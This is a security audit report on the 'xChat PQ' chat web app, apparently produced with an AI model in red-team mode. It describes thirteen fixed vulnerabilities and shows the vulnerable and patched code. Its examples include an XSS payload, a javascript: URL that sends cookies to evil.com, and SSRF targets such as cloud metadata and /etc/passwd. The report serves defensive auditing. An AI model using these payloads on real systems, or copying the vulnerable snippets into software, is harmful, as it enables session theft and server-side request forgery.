# xChat PQ — Security Audit Report

**Date:** 2026-03-14
**Scope:** `webapp/server.js`, `webapp/public/xchat.js`, `tools/xchat-publish.js` — focused on new features: DNS gateway, gossip/federation, relay CDN, and full client-side re-audit
**Auditor:** Claude Sonnet 4.6 (red-team mode, parallel subagents) + manual review
**Trigger:** User-requested full red-team audit following addition of DNS gateway, site-announce gossip, IPFS CDN prefetch, and cross-relay federation key discovery

---

## Executive Summary

Three parallel red-team agents attacked (1) the server backend, (2) the client-side crypto and XSS surface, and (3) the new features (DNS gateway, gossip, federation). The audit identified **2 CRITICAL**, **4 HIGH**, **4 MEDIUM**, and **3 LOW** findings. All findings were fixed in the same session.

The most significant issues were: an href-injection in the URL linkifier allowing attribute breakout via HTML-entity-encoded quotes; unescaped `explorerUrl` in downloaded receipt HTML allowing `javascript:` execution; a chosen-message Ed25519 oracle via repeated `auth_challenge` frames after auth completion; and a path-traversal bypass in `prefetchSite` that could overwrite the verified `manifest.json` with site content.

The cryptographic core (ML-KEM-768, AES-256-GCM, Ed25519, stealth addresses) remains sound. No cryptographic vulnerabilities were found.

**Final status: All CRITICAL and HIGH findings fixed. All MEDIUM and LOW findings fixed. 0 open findings.**

---

## CRITICAL Findings

### CRIT-001: XSS via `linkifyHtml` href Injection (xchat.js)

**Severity:** Critical
**File:** `webapp/public/xchat.js` — `linkifyHtml()`

**Problem:** The URL regex matched raw HTML content (post-escape). The URL was spliced directly into an `href` attribute without escaping:

```js
return `<a href="${clean}" target="_blank" ...>${display}</a>`;
```

The URL regex pattern `[^\s<>"']+` excluded `<`, `>`, `"`, and `'` but **not HTML entities**. A URL containing `&quot;` in a message would survive `escapeHtml()` as the literal string `&quot;` (already escaped), and the regex would match it as part of the URL. This allowed an attacker to craft a message like:

```
https://evil.com/&quot;onmouseover=&quot;alert(1)
```

which, after linkification, would produce:

```html
<a href="https://evil.com/" onmouseover="alert(1)" ...>
```

**Fix:** Both `href` and display text are now sanitized:

```js
return `<a href="${escapeHtml(safeUrl(clean))}" target="_blank" rel="noopener noreferrer" class="msg-link">${escapeHtml(display)}</a>${trail}`;
```

`safeUrl()` rejects non-http(s) schemes and re-encodes `'`/`"`. `escapeHtml()` then HTML-encodes the result for safe attribute embedding.

---

### CRIT-002: `javascript:` URL in Downloaded Receipt HTML (xchat.js)

**Severity:** Critical
**File:** `webapp/public/xchat.js` — `downloadPaymentReceipt()`

**Problem:** Payment receipts are generated as standalone HTML files and downloaded to the user's machine. The receipt builder embedded `conf.explorerUrl` directly into `<a href="...">` anchor tags without any sanitization:

```js
const tx1Url = conf.explorerUrl || `https://explorer.testnet.x1.xyz/tx/${tx1Sig}`;
// ...
`<a href="${tx1Url}" target="_blank">${tx1Sig}</a>`
```

`conf.explorerUrl` comes from a received payment confirmation message. An attacker who sends a crafted payment confirmation with `explorerUrl: "javascript:fetch('https://evil.com?k='+document.cookie)"` would produce a receipt HTML where clicking "Payment TX" executes arbitrary JavaScript when the victim opens the downloaded file.

**Fix:** Both `tx1Url` and `tx2Url` are now passed through `safeUrl()` before inclusion:

```js
const tx1Url = safeUrl(conf.explorerUrl || `https://explorer.testnet.x1.xyz/tx/${tx1Sig}`);
const tx2Url = tx2Sig ? safeUrl(`https://explorer.testnet.x1.xyz/tx/${tx2Sig}`) : null;
```

`safeUrl()` returns `'#'` for any non-http(s) scheme, neutralising `javascript:`, `data:`, and `vbscript:` URIs.

---

## HIGH Findings

### HIGH-001: Ed25519 Auth-Challenge Oracle (xchat.js)

**Severity:** High
**File:** `webapp/public/xchat.js` — `ws.onmessage` auth_challenge handler

**Problem:** The client unconditionally signed and returned any `auth_challenge` nonce from the relay, even after authentication was already complete:

```js
if (data.type === 'auth_challenge') {
    const nonce = b64decode(data.nonce);
    const sig = signRaw(state.pqIdentity.signPrivKey, nonce);
    ws.send(JSON.stringify({ type: 'auth_response', sig: b64encode(sig) }));
    return;
}
```

A compromised or malicious relay could send repeated `auth_challenge` frames after `auth_success`, obtaining Ed25519 signatures over arbitrary 32-byte nonces chosen by the attacker. This constitutes a **chosen-message signing oracle** — an attacker accumulating enough signatures could theoretically attempt lattice-based key recovery against Ed25519.

**Fix:** A per-connection `_authComplete` flag is set on `auth_success`. Subsequent `auth_challenge` frames are silently dropped:

```js
if (data.type === 'auth_challenge') {
    if (ws._authComplete) {
        console.warn('[Relay] auth_challenge after auth_success — ignoring');
        return;
    }
    // ... sign and respond
} else if (data.type === 'auth_success') {
    ws._authComplete = true;
    state.relayWs = ws;
    // ...
}
```

---

### HIGH-002: Receipt Download Buttons — `confB64` in Single-Quoted `onclick` (xchat.js)

**Severity:** High
**File:** `webapp/public/xchat.js` — `renderMessageContent()` payment confirm card

**Problem:** Receipt download buttons embedded the base64-encoded payment confirmation directly in single-quoted `onclick` attributes:

```js
`<button onclick="downloadPaymentReceipt('payment','${confB64}')" ...>`
```

While `btoa()` output is technically restricted to `[A-Za-z0-9+/=]` and cannot directly break out of single-quoted attributes, this pattern creates a fragile implicit dependency on `btoa` output constraints. Any future refactor that changes how `confB64` is produced (e.g. URL-safe base64, JSON encoding) could introduce breakout without an obvious code change. It also conflicts with the project's established pattern of using `data-*` attributes for all user-controlled data in `onclick` handlers.

**Fix:** Converted to `data-mode` / `data-conf` attributes with `this.dataset.*` access:

```js
`<button data-mode="payment" data-conf="${confB64}" onclick="downloadPaymentReceipt(this.dataset.mode,this.dataset.conf)" ...>`
```

This is consistent with the `claimStealthPayment` button (already using `data-conf`) and with the Explorer button (already using `data-explorer-url`).

---

### HIGH-003: `GATEWAY_HOST_SUFFIX` Bypass via Crafted `Host` Header (server.js)

**Severity:** High
**File:** `webapp/server.js` — gateway subdomain rewrite middleware

**Problem:** When `GATEWAY_HOST_SUFFIX=.to` is set, the middleware extracted the `.x1` domain by stripping the suffix from the `Host` header with no format validation:

```js
const x1domain = host.slice(0, -GATEWAY_HOST_SUFFIX.length); // "alice.x1"
req.url = `/x1dns/${encodeURIComponent(x1domain)}...`;
```

A request with `Host: 192.168.1.1.to` would produce `x1domain = '192.168.1.1'` — a raw IP address, bypassing the `.x1`-format assumption and potentially routing an internal-looking domain through the DNS gateway. An attacker controlling DNS for `0192.168.1.1` (dotted-octal) could set a `dnslink=/ipfs/...` TXT record and load content via the relay with a deceptive origin.

**Fix:** `x1domain` is validated against a strict regex before the rewrite is applied:

```js
if (!/^[a-z0-9][a-z0-9._-]*\.x1$/i.test(x1domain)) return next();
```

Non-matching hosts (IPs, non-.x1 TLDs, empty strings) pass through the middleware unmodified.

---

### HIGH-004: `prefetchSite` Overwrites Verified `manifest.json` (server.js)

**Severity:** High (mitigated to Medium in practice — site files are SHA-256 hash-verified before write)
**File:** `webapp/server.js` — `prefetchSite()`

**Problem:** The `prefetchSite` file loop iterated over all `(relPath, hash)` pairs in `manifest.files` and wrote each to the local cache directory:

```js
for (const [relPath, expectedHash] of fileEntries) {
    // path traversal guard ...
    const cachedPath = join(hashDir, relPath);
    // ... fetch, hash-verify, write
    writeFileSync(cachedPath, data);
}
```

If a publisher included a file literally named `manifest.json` in their site, its hash would be listed in `manifest.files`, it would pass the per-file SHA-256 verification, and it would be written to `hashDir/manifest.json` — **overwriting the previously verified canonical manifest**. The authoritative manifest (Ed25519-signed and SHA-256-verified at fetch time) would be replaced with attacker-controlled content. Subsequent requests via `/x1dns/:domain/*` read this cached manifest to verify sub-resource hashes, so the attacker could substitute arbitrary file hashes.

**Fix:** `manifest.json` is unconditionally skipped in the file loop:

```js
if (relPath === 'manifest.json') continue; // generated fresh — not part of site content
```

---

## MEDIUM Findings

### MED-001: SVG Delivered as Inline Viewable via IPFS File Transfer (xchat.js)

**Severity:** Medium
**File:** `webapp/public/xchat.js` — `renderIpfsFileAttachment()`

**Problem:** The `isViewable` flag (which controls whether a decrypted IPFS file is rendered inline as an `<img>` or `<video>`) included all `image/*` MIME types:

```js
const isViewable = isImage || mime?.startsWith('video/') || mime?.startsWith('audio/');
```

SVG is an `image/` subtype but is an active content format — SVG files can embed `<script>` tags, event handlers, and `<foreignObject>` elements. Rendering an attacker-supplied SVG inline in a chat bubble would execute arbitrary JavaScript in the page context, bypassing the per-message `escapeHtml` protections.

**Fix:** `image/svg+xml` is excluded from the viewable set:

```js
const isViewable = (isImage && mime !== 'image/svg+xml') || mime?.startsWith('video/') || mime?.startsWith('audio/');
```

SVG files are still downloadable via the "Decrypt & Download" path — they are never rendered inline.

---

### MED-002: `escapeHtml()` Called with `null` or `undefined` (xchat.js)

**Severity:** Medium (defense-in-depth)
**File:** `webapp/public/xchat.js` — `escapeHtml()`

**Problem:** `escapeHtml()` used `div.textContent = text` with no null guard. Passing `null` or `undefined` would coerce to the string `"null"` or `"undefined"` and render that literal text into the HTML output. While not directly exploitable as XSS (the coerced string contains no special HTML characters), it produces incorrect UI output and may mask bugs where a null field in a payment confirmation or identity bundle is rendered as the word "null" — potentially confusing users about payment amounts, addresses, or memo fields.

**Fix:** Added an early null guard:

```js
function escapeHtml(text) {
    if (text == null) return '';
    // ...
}
```

---

### MED-003: `manifest.json` in Site Directory Causes Duplicate Upload (xchat-publish.js)

**Severity:** Medium (data integrity)
**File:** `tools/xchat-publish.js` — `collectFiles()`

**Problem:** `collectFiles()` collected all non-hidden files in the site directory, including any pre-existing `manifest.json`. This caused two problems:
1. The old `manifest.json` would be hashed and its hash listed in the new `manifest.files`, creating a circular dependency (the manifest lists a hash of itself).
2. The old manifest would be uploaded as a site file alongside the freshly generated manifest, resulting in two `manifest.json` entries in the IPFS directory — one being the attacker-observable stale version.

**Fix:** `collectFiles()` now skips `manifest.json` at the top level:

```js
if (entry === 'manifest.json') continue; // generated fresh — not part of site content
```

---

### MED-004: `--home-relay` SSRF via Arbitrary URL (xchat-publish.js)

**Severity:** Medium
**File:** `tools/xchat-publish.js` — gossip announce section

**Problem:** The `--home-relay` URL was used to construct the announce endpoint with no validation beyond stripping a trailing slash:

```js
const homeRelayUrl = opts.homeRelay.replace(/\/$/, '');
const announceUrl = `${homeRelayUrl}/api/relay/site-announce`;
```

An attacker (or misconfigured user) who ran the publish tool with `--home-relay file:///etc/passwd` or `--home-relay http://169.254.169.254/latest/meta-data` could cause the Node.js `fetch()` call to read arbitrary local files or reach cloud metadata endpoints — constituting a server-side request forgery in the context of the CLI tool.

**Fix:** The URL is now parsed and validated before use:

```js
let homeRelayUrl;
try {
    const u = new URL(opts.homeRelay);
    if (u.protocol !== 'https:' && u.protocol !== 'http:') throw new Error('only http(s) URLs allowed');
    homeRelayUrl = u.origin; // strips any path/query
} catch (e) {
    console.error(`Error: --home-relay must be a valid http(s) URL: ${e.message}`);
    process.exit(1);
}
```

`u.origin` is used (not `u.href`) so any path appended to the flag value is discarded before `/api/relay/site-announce` is appended.

---

## LOW Findings

### LOW-001: `web3` Used Before Initialisation in `lookupContactOnRemoteRelay` (xchat.js)

**Severity:** Low
**File:** `webapp/public/xchat.js` — `lookupContactOnRemoteRelay()`

**Problem:** The function referenced a module-level `web3` variable (always `undefined` at the point of the call) instead of calling `await getWeb3()`:

```js
const record = await lookupRelayByDomain(relayDomain, X1_TESTNET_RPC, web3);
```

`lookupRelayByDomain` requires a live `@solana/web3.js` connection object. Passing `undefined` caused the on-chain relay URL lookup to silently fail on every call, falling back to the direct `https://${relayDomain}` construction — bypassing the authoritative relay URL resolution and SSRF validation that `lookupRelayByDomain` provides.

**Fix:**

```js
const record = await lookupRelayByDomain(relayDomain, X1_TESTNET_RPC, await getWeb3());
```

---

### LOW-002: `claimStealthPayment` Does Not Verify Derived `stealthPubKey` (xchat.js)

**Severity:** Low
**File:** `webapp/public/xchat.js` — `window.claimStealthPayment()`

**Problem:** After deriving `{ stealthPubKey, stealthSeed }` from `claimStealthAddress(signPrivKey, ephX25519Pub)`, the function immediately built a `Keypair.fromSeed(stealthSeed)` and swept the balance, without verifying that the derived public key matches `conf.stealthAddress`. If a payment confirmation message contained a mismatched or corrupted `stealthEphPub`, the derived stealth account would have zero balance and the claim transaction would fail with a confusing error — but no integrity check would fire. A more serious edge case: a buggy sender encoding a wrong `stealthEphPub` could cause the recipient to sweep a different stealth account entirely.

**Fix:** Derived key is compared against `conf.stealthAddress` before proceeding:

```js
const { stealthPubKey, stealthSeed } = claimStealthAddress(state.pqIdentity.signPrivKey, ephX25519Pub);
if (conf.stealthAddress && b58encode(stealthPubKey) !== conf.stealthAddress) {
    throw new Error('Stealth address mismatch — this payment was not sent to your identity');
}
```

---

### LOW-003: `isPrivateUrl` Does Not Block Dotted-Octal or Bracketed IPv6 Loopback (server.js)

**Severity:** Low (defence-in-depth; already mitigated by `new URL()` normalisation in most call sites)
**File:** `webapp/server.js` — `isPrivateUrl()`

**Problem:** `isPrivateUrl()` explicitly blocked `127.0.0.1`, `::1`, `0x7f000001`, and `2130706433` but missed two less-common loopback representations:
- **Dotted-octal:** `0177.0.0.1` → resolves to 127.0.0.1
- **Bracketed IPv6:** `[::1]` → some URL parsers treat this as the host `[::1]` rather than stripping brackets

These forms could bypass the SSRF guard in environments where the HTTP client does not normalise the hostname before TCP resolution.

**Fix:** Two additional patterns added to `isPrivateUrl()`:

```js
if (/^(0x7f|2130706433|017700000001|0177\.)/i.test(hostname)) return true;
if (/^\[::1\]$/.test(hostname)) return true;
```

---

## Architecture Note: Federation Key Trust (TOFU)

**Not a finding — documented for awareness.**

The `fetchRelayPubkey()` function uses Trust-On-First-Use (TOFU) to cache relay public keys obtained from `/api/relay/info`. A malicious first-hop relay can serve any public key for itself and sign valid announce envelopes, then be treated as a trusted peer. Full mitigation requires on-chain relay registration lookup (Phase 1 anchor program already deployed; `lookupRelayByDomain()` exists but is not yet called in `fetchRelayPubkey()`).

The existing `source: 'remote'` flag on federation-sourced contact keys already forces client-side on-chain re-verification for identity keys. The same approach should be applied to relay pubkeys once `lookupRelayByDomain()` integration is complete.

**Current mitigation:** relay-forwarded announces require a valid Ed25519 signature matching the TOFU-cached key; a relay that serves a wrong key would need to also control the DNS/network path to the target relay's `/api/relay/info` endpoint to impersonate it.

---

## Post-Audit Fixes Summary

| ID | Severity | File | Status |
|---|---|---|---|
| CRIT-001 | Critical | xchat.js `linkifyHtml` href injection | ✅ Fixed |
| CRIT-002 | Critical | xchat.js receipt HTML `explorerUrl` unescaped | ✅ Fixed |
| HIGH-001 | High | xchat.js auth_challenge Ed25519 oracle | ✅ Fixed |
| HIGH-002 | High | xchat.js `confB64` in single-quoted onclick | ✅ Fixed |
| HIGH-003 | High | server.js GATEWAY_HOST_SUFFIX Host header bypass | ✅ Fixed |
| HIGH-004 | High | server.js `prefetchSite` manifest.json overwrite | ✅ Fixed |
| MED-001 | Medium | xchat.js SVG inline render (XSS via IPFS) | ✅ Fixed |
| MED-002 | Medium | xchat.js `escapeHtml(null)` coercion | ✅ Fixed |
| MED-003 | Medium | xchat-publish.js manifest.json duplicate upload | ✅ Fixed |
| MED-004 | Medium | xchat-publish.js `--home-relay` SSRF | ✅ Fixed |
| LOW-001 | Low | xchat.js `web3` undefined in remote relay lookup | ✅ Fixed |
| LOW-002 | Low | xchat.js stealth claim missing pubkey verification | ✅ Fixed |
| LOW-003 | Low | server.js dotted-octal / bracketed IPv6 SSRF bypass | ✅ Fixed (prior session) |

**0 open findings. xchat.js version bumped to `?v=20260314c`.**
